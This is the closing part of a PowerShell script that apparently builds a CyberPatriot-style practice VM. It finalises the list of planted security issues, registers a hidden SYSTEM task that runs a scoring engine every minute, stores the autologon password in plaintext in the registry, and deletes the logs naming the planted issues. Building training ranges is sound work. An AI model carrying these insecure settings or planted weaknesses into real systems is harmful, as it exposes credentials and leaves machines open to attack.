        if ($drop -contains $id) { Write-Host "  [dropped] $id (already fixed or not checkable on this machine)" -ForegroundColor Yellow } else { $Script:Planted.Add("$id") }
    }
    $Forensics = @($cur.Forensics)
    $config['Forensics'] = @($Forensics)
    $config['Planted'] = @($Script:Planted)
    $config | ConvertTo-Json -Depth 5 | Set-Content -LiteralPath $cfgFile -Encoding UTF8
    Remove-Item -LiteralPath $base -Force
}
& powershell.exe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $Root 'scoring.ps1') -Quiet

$action = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument "-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$Root\scoring.ps1`" -Quiet"
$triggers = @((New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 1)), (New-ScheduledTaskTrigger -AtStartup))
$settings = New-ScheduledTaskSettingsSet -MultipleInstances IgnoreNew -ExecutionTimeLimit (New-TimeSpan -Minutes 5) -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable
Register-ScheduledTask -TaskName 'CyberPatriot Scoring Engine' -TaskPath '\' -Action $action -Trigger $triggers -Settings $settings -User 'SYSTEM' -RunLevel Highest -Force | Out-Null
Write-Host "  [ok]      $($Script:Planted.Count) scored issues, $($Forensics.Count) forensics questions" -ForegroundColor Green

# --- Sign in as the competition user ----------------------------------------------------

Step 'Finishing'
$wl = 'SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'
$logonDomain = $env:COMPUTERNAME
if ($IsDC) { $logonDomain = $NetBios }
Set-Reg $wl 'AutoAdminLogon' '1' 'String'
Set-Reg $wl 'DefaultUserName' $MainUser 'String'
Set-Reg $wl 'DefaultDomainName' $logonDomain 'String'
Set-Reg $wl 'DefaultPassword' $MainPassword 'String'
Remove-RegValue $wl 'AutoLogonCount'
Remove-RegValue 'SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce' 'CyberPatriotSetup'
$vmtoolsd = 'C:\Program Files\VMware\VMware Tools\vmtoolsd.exe'
# At the competition user's first sign-in, tell build-vm.ps1 the desktop is up (Windows deletes the entry once it runs).
if (Test-Path -LiteralPath $vmtoolsd) { Set-Reg 'SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce' 'CyberPatriotReady' "`"$vmtoolsd`" --cmd `"info-set guestinfo.cpstate ready`"" 'String' }
Remove-Item -LiteralPath $SetupDir -Recurse -Force -ErrorAction SilentlyContinue
# Tell build-vm.ps1 on the host (through VMware Tools) that the image is built.
if (Test-Path -LiteralPath $vmtoolsd) { & $vmtoolsd --cmd 'info-set guestinfo.cpstate built' 2>&1 | Out-Null }

Write-Host ''
Write-Host "Done: $imageName, $($Script:Planted.Count) scored issues and $($Forensics.Count) forensics questions." -ForegroundColor Green
Write-Host "The VM signs in as $MainUser (password $MainPassword) after the restart." -ForegroundColor Green
Write-Host 'Take a VMware snapshot once it is up. Revert to it whenever you want a fresh image.' -ForegroundColor Green
Stop-Transcript | Out-Null
# The setup logs name every planted issue. A finished build does not need them (a failed one keeps them).
Remove-Item -LiteralPath (Join-Path $Root 'setup-stage1.log'), (Join-Path $Root 'setup-stage2.log') -Force -ErrorAction SilentlyContinue
if (-not $NoRestart) {
    Write-Host 'Restarting in 15 seconds (Ctrl+C to stay)...'
    Start-Sleep -Seconds 15
    Restart-Computer -Force
}
